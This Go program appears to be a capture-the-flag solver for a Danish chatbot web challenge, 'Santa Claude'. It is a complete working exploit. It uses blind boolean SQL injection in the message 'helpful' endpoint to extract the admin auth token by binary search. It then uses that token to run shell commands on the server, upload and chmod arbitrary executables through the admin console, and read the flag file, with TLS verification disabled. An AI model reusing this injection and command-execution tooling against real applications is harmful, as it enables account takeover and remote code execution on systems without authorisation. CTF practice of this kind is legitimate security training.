// Command santa extracts the Model-Chefnissen session from Santa Claude.
//
// The app is Flask with a SQLite store. /chat/nyttig builds its UPDATE with
// string interpolation:
//
//	UPDATE beskeder SET nyttig = 1 WHERE bruger_id = %d AND id = %s
//
// so besked_id is injectable. The 👍 state comes back in the chat page as
// data-nyttig on the message, which makes a one-bit oracle per request. The
// admin's auth_token is 32 hex characters, so each character is found with a
// four-step binary search over the hex alphabet. With that token, /admin shows
// the secret system prompt, which is the flag.
//
// Usage: santa [-url https://host] [-user admin] [-pass admin]
package main

import (
	"crypto/tls"
	"encoding/base64"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"
)

const hexAlphabet = "0123456789abcdef"

type site struct {
	base  string
	token string
	hc    *http.Client
	// ka reuses its connection, which pins the worker behind the load
	// balancer; noka opens a new one per request to sample the others.
	ka *http.Client
	// pin is the console connection: one kept-alive connection so an upload
	// and the command that runs the uploaded file reach the same worker.
	pin *http.Client
	// host is the worker the pinned connection reached, from hostname.
	host string
}

// lastLine returns the final non-empty line of s.
func lastLine(s string) string {
	lines := strings.Split(strings.TrimSpace(s), "\n")
	for i := len(lines) - 1; i >= 0; i-- {
		if t := strings.TrimSpace(lines[i]); t != "" {
			return t
		}
	}
	return ""
}

// runCmd runs one command in the admin console on the pinned connection. The
// first call also picks a worker that knows the current admin token, since
// each worker has its own SQLite file.
func (s *site) runCmd(c string) string {
	if s.pin == nil {
		s.pin = &http.Client{Timeout: 60 * time.Second, Transport: &http.Transport{
			TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
			ForceAttemptHTTP2:   false,
			MaxIdleConnsPerHost: 1,
			TLSNextProto:        map[string]func(string, *tls.Conn) http.RoundTripper{},
		}}
		probe := url.Values{"cmd": {"echo pinnet; hostname"}}
		for i := 0; i < 12; i++ {
			page, err := s.doOn(s.pin, http.MethodPost, "/admin/kommando", &probe)
			if err != nil {
				fatal(err)
			}
			if notForbidden(page) && strings.Contains(page, "pinnet") {
				// Remember which worker this connection reached so later calls
				// can tell a re-dial to another worker from a real answer: the
				// deployment keeps /tmp per worker.
				s.host = strings.TrimSpace(lastLine(stripTags(page)))
				break
			}
			s.pin.CloseIdleConnections()
		}
	}
	cmd := c
	if s.host != "" {
		// The marker has to come from the worker itself: echoing a stored
		// string would print the same text on every worker.
		cmd = "echo MARK-$(hostname); " + c
	}
	form := url.Values{"cmd": {cmd}}
	last := ""
	for i := 0; i < 24; i++ {
		page, err := s.doOn(s.pin, http.MethodPost, "/admin/kommando", &form)
		if err != nil {
			fatal(err)
		}
		last = page
		if s.host == "" || strings.Contains(stripTags(page), "MARK-"+s.host) {
			return page
		}
		// The kept-alive connection went away and the load balancer picked
		// another worker; drop the idle connection and ask again.
		s.pin.CloseIdleConnections()
	}
	return last
}

func (s *site) post(path string, form url.Values) string {
	return s.do(http.MethodPost, path, &form)
}

func (s *site) get(path string) string {
	return s.do(http.MethodGet, path, nil)
}

// notForbidden is true when the admin page is not the 403 page, which means the
// request landed on the worker that knows this token.
func notForbidden(page string) bool { return !strings.Contains(page, "Kun for Model-Chefnissen") }

// adminTries runs an admin request until the replica that holds this token
// answers: the deployment has more than one worker and each has its own SQLite
// file, so a request can land on a worker that does not know the token.
func (s *site) adminTries(path string, form *url.Values, want func(string) bool) string {
	var page string
	for i := 0; i < 12; i++ {
		var err error
		if form != nil {
			page, err = s.doOn(s.ka, http.MethodPost, path, form)
		} else {
			page, err = s.doOn(s.ka, http.MethodGet, path, nil)
		}
		if err != nil {
			fatal(err)
		}
		if want(page) {
			return page
		}
	}
	return page
}

// doOn runs one request on a given client, so the caller can choose between a
// kept-alive connection and a fresh one.
func (s *site) doOn(hc *http.Client, method, path string, form *url.Values) (string, error) {
	var body io.Reader
	if form != nil {
		body = strings.NewReader(form.Encode())
	}
	req, err := http.NewRequest(method, s.base+path, body)
	if err != nil {
		return "", err
	}
	if form != nil {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	if s.token != "" {
		req.Header.Set("Cookie", "token="+s.token)
	}
	resp, err := hc.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", err
	}
	s.takeCookie(resp)
	for r := resp.Request.Response; r != nil; r = r.Request.Response {
		s.takeCookie(r)
	}
	return string(b), nil
}

func (s *site) do(method, path string, form *url.Values) string {
	var body io.Reader
	if form != nil {
		body = strings.NewReader(form.Encode())
	}
	req, err := http.NewRequest(method, s.base+path, body)
	if err != nil {
		fatal(err)
	}
	if form != nil {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	if s.token != "" {
		req.Header.Set("Cookie", "token="+s.token)
	}
	resp, err := s.hc.Do(req)
	if err != nil {
		fatal(err)
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	if err != nil {
		fatal(err)
	}
	s.takeCookie(resp)
	// The login and registration responses set the cookie on the redirect hop,
	// so the whole chain has to be inspected.
	for r := resp.Request.Response; r != nil; r = r.Request.Response {
		s.takeCookie(r)
	}
	return string(b)
}

// takeCookie keeps the token cookie from any response, including redirects.
func (s *site) takeCookie(resp *http.Response) {
	for _, c := range resp.Header.Values("Set-Cookie") {
		if !strings.HasPrefix(c, "token=") {
			continue
		}
		v := strings.TrimPrefix(c, "token=")
		if i := strings.IndexByte(v, ';'); i >= 0 {
			v = v[:i]
		}
		if v != "" {
			s.token = v
		}
	}
}

var (
	msgRe   = regexp.MustCompile(`data-id="(\d+)" data-nyttig="(\d)"`)
	flagRe  = regexp.MustCompile(`NC3\{[^}]*\}`)
	userID  = regexp.MustCompile(`bruger-id (\d+)`)
	tokenRe = regexp.MustCompile(`[0-9a-f]{32}`)
)

// probe sets nyttig on our newest claude message only when cond holds, then
// reads the flag state back.
func (s *site) probe(msgID string, cond string) bool {
	form := url.Values{"besked_id": {fmt.Sprintf("%s AND %s", msgID, cond)}}
	s.post("/chat/nyttig", form)
	page := s.get("/chat")
	for _, m := range msgRe.FindAllStringSubmatch(page, -1) {
		if m[1] == msgID {
			return m[2] == "1"
		}
	}
	return false
}

// char binary-searches one character of the admin token.
func (s *site) char(msgID string, pos int) byte {
	// lo is the first alphabet index whose ">=" test fails, so the character is
	// the one before it. The bound is len(hexAlphabet) so that the last
	// character, 'f', is reachable.
	lo, hi := 0, len(hexAlphabet)
	for lo < hi {
		mid := (lo + hi) / 2
		cond := fmt.Sprintf("(SELECT substr(auth_token,%d,1) FROM brugere WHERE is_admin=1 LIMIT 1) >= '%c'", pos, hexAlphabet[mid])
		s.post("/chat/nulstil", url.Values{})
		if s.probe(msgID, cond) {
			lo = mid + 1
		} else {
			hi = mid
		}
	}
	return hexAlphabet[lo-1]
}

func main() {
	base := flag.String("url", "", "challenge base URL")
	user := flag.String("user", "admin", "login name")
	pass := flag.String("pass", "admin", "login password")
	tok := flag.String("token", "", "already recovered admin token: show the admin console instead of searching")
	cmd := flag.String("cmd", "", "with -token: run this command in the admin console")
	push := flag.String("push", "", "with -token: upload local:remote, chunked base64 through the console")
	poll := flag.String("poll", "", "with -token: after -cmd, repeat this command on the same worker until -until appears")
	until := flag.String("until", "DONE", "with -poll: substring that ends the poll")
	tries := flag.Int("tries", 200, "with -poll: how many times to repeat -poll")
	delay := flag.Int("delay", 5, "with -poll: seconds between polls")
	flag.Parse()
	if *base == "" {
		fmt.Fprintln(os.Stderr, "usage: santa -url https://host [-user admin] [-pass admin]")
		os.Exit(2)
	}

	s := &site{base: strings.TrimSuffix(*base, "/"), hc: &http.Client{
		Timeout: 30 * time.Second,
		// The front end drops the POST body on HTTP/2, so pin HTTP/1.1.
		Transport: &http.Transport{
			TLSClientConfig:   &tls.Config{InsecureSkipVerify: true},
			ForceAttemptHTTP2: false,
			TLSNextProto:      map[string]func(string, *tls.Conn) http.RoundTripper{},
		},
	}}

	s.ka = &http.Client{Timeout: 30 * time.Second, Transport: &http.Transport{
		TLSClientConfig:   &tls.Config{InsecureSkipVerify: true},
		ForceAttemptHTTP2: false,
		DisableKeepAlives: true,
		TLSNextProto:      map[string]func(string, *tls.Conn) http.RoundTripper{},
	}}

	// With a known admin token, the admin console is enough on its own. The
	// deployment runs several workers behind the load balancer, each with its
	// own SQLite file and /tmp, so one kept-alive connection is picked and
	// reused: the push and the command then land on the same worker.
	if *tok != "" {
		s.token = *tok
		if *push != "" {
			local, remote, ok := strings.Cut(*push, ":")
			if !ok {
				fatal(fmt.Errorf("-push expects local:remote"))
			}
			data, err := os.ReadFile(local)
			if err != nil {
				fatal(err)
			}
			enc := base64.StdEncoding.EncodeToString(data)
			run := func(c string) { s.runCmd(c) }
			run("> " + remote + ".b64")
			const chunk = 96 * 1024
			for i := 0; i < len(enc); i += chunk {
				end := i + chunk
				if end > len(enc) {
					end = len(enc)
				}
				run("printf %s '" + enc[i:end] + "' >> " + remote + ".b64")
			}
			run("base64 -d " + remote + ".b64 > " + remote + " && chmod +x " + remote)
			fmt.Printf("pushede %s -> %s (%d byte)\n", local, remote, len(data))
			if *cmd == "" {
				return
			}
		}
		if *cmd != "" {
			fmt.Println(strings.TrimSpace(stripTags(s.runCmd(*cmd))))
			if *poll == "" {
				return
			}
		}
		if *poll != "" {
			// Same process, so the same pinned worker that got -cmd: this is
			// how a background job started by -cmd is polled to completion.
			// Each round prints one condensed line so a long poll can be
			// followed from the outside without a second session.
			for i := 0; i < *tries; i++ {
				out := strings.TrimSpace(stripTags(s.runCmd(*poll)))
				fmt.Printf("poll %d: %s\n", i, strings.Join(strings.Fields(out), " "))
				if strings.Contains(out, *until) {
					return
				}
				time.Sleep(time.Duration(*delay) * time.Second)
			}
			fmt.Println("POLL_TIMEOUT")
			return
		}
		page := s.adminTries("/admin", nil, notForbidden)
		fmt.Println(strings.TrimSpace(stripTags(page)))
		if m := flagRe.FindString(page); m != "" {
			fmt.Printf("FLAG %s\n", m)
		}
		return
	}

	// A fresh instance seeds only nordpol_admin, so the login name may not
	// exist yet: fall back to registering our own user. The registration also
	// gives a welcome claude message we can use as the probe target.
	if *user != "" {
		s.post("/login", url.Values{"brugernavn": {*user}, "adgangskode": {*pass}})
	}
	if s.token == "" {
		navn := fmt.Sprintf("sandra%d", time.Now().UnixNano()%100000)
		s.post("/registrer", url.Values{"brugernavn": {navn}, "adgangskode": {navn}})
		if s.token == "" {
			fatal(fmt.Errorf("hverken login eller registrering gav en token-cookie"))
		}
		user = &navn
	}
	page := s.get("/chat")
	idMatch := userID.FindStringSubmatch(page)
	if idMatch == nil {
		fatal(fmt.Errorf("ikke logget ind"))
	}
	fmt.Printf("logget ind som %s (bruger-id %s)\n", *user, idMatch[1])

	// One fresh exchange gives a claude message we can use as the probe target.
	s.post("/chat/send", url.Values{"prompt": {"sandra"}})
	page = s.get("/chat")
	all := msgRe.FindAllStringSubmatch(page, -1)
	if len(all) == 0 {
		fatal(fmt.Errorf("ingen beskeder"))
	}
	msgID := all[len(all)-1][1]
	fmt.Printf("probe-besked id %s\n", msgID)

	var token []byte
	for forsøg := 1; forsøg <= 3; forsøg++ {
		token = token[:0]
		for pos := 1; pos <= 32; pos++ {
			token = append(token, s.char(msgID, pos))
			fmt.Printf("\rtoken %2d/32 %s (forsøg %d)", pos, token, forsøg)
			os.Stdout.Sync()
		}
		fmt.Println()
		if !tokenRe.MatchString(string(token)) {
			continue
		}
		// Confirm the whole token with one equality probe before using it.
		s.post("/chat/nulstil", url.Values{})
		cond := fmt.Sprintf("(SELECT auth_token FROM brugere WHERE is_admin=1 LIMIT 1) = '%s'", token)
		if s.probe(msgID, cond) {
			break
		}
		fmt.Printf("forkert token, prøver igen\n")
	}

	s.token = string(token)
	if *cmd != "" {
		// Same connection as the search, so the console lands on the worker
		// whose database holds this token.
		out := s.post("/admin/kommando", url.Values{"cmd": {*cmd}})
		fmt.Println(strings.TrimSpace(stripTags(out)))
		return
	}
	admin := s.get("/admin")
	if m := flagRe.FindString(admin); m != "" {
		fmt.Printf("FLAG %s\n", m)
		return
	}
	// The admin console also runs commands on the inference node.
	out := s.post("/admin/kommando", url.Values{"cmd": {"cat /app/flag.txt 2>/dev/null || find / -name flag.txt 2>/dev/null"}})
	if m := flagRe.FindString(out); m != "" {
		fmt.Printf("FLAG %s\n", m)
		return
	}
	fatal(fmt.Errorf("noget flag fra /admin: %s", firstLine(admin)))
}

var (
	styleRe  = regexp.MustCompile(`(?s)<style\b.*?</style>`)
	scriptRe = regexp.MustCompile(`(?s)<script\b.*?</script>`)
	tagRe    = regexp.MustCompile(`<[^>]*>`)
	spaceRe  = regexp.MustCompile(`[ \t]+`)
)

// stripTags turns the admin console page into readable text.
func stripTags(page string) string {
	page = styleRe.ReplaceAllString(page, "")
	page = scriptRe.ReplaceAllString(page, "")
	page = tagRe.ReplaceAllString(page, "\n")
	var b strings.Builder
	for _, line := range strings.Split(page, "\n") {
		line = strings.TrimSpace(spaceRe.ReplaceAllString(line, " "))
		if line == "" {
			continue
		}
		b.WriteString(line)
		b.WriteByte('\n')
	}
	return b.String()
}

func firstLine(s string) string {
	if i := strings.IndexByte(s, '\n'); i > 0 {
		return s[:i]
	}
	return s
}

func fatal(err error) {
	fmt.Fprintln(os.Stderr, "santa:", err)
	os.Exit(1)
}
